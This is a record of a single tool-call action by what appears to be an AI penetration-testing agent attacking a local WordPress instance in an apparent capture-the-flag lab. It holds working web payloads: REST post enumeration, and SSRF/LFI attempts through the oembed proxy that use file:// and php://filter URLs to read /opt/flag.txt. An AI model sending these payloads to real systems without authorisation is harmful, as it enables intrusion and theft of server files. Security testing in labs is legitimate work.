# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"enum-post-ids","params":{"max-body-size":3000,"packet":"GET /?rest_route=/wp/v2/posts HTTP/1.1\r\nHost: 127.0.0.1:32828\r\nUser-Agent: Mozilla/5.0\r\n\r\n","redirect-times":0},"reason":"枚举文章拿有效 post ID","tool_name":"do_http_request"},{"identifier":"oembed-proxy-ssrf","params":{"method":"GET","url":"http://127.0.0.1:32828/?rest_route=/oembed/1.0/proxy\u0026url=file:///opt/flag.txt"},"reason":"oembed proxy 接口 SSRF/LFI 尝试","tool_name":"do_http_request"},{"identifier":"oembed-proxy-phpfilter","params":{"method":"GET","url":"http://127.0.0.1:32828/?rest_route=/oembed/1.0/proxy\u0026url=php://filter/read=convert.base64-encode/resource=/opt/flag.txt"},"reason":"oembed proxy php://filter 尝试","tool_name":"do_http_request"}],"identifier":"posts_and_oembed_ssrf"}
```

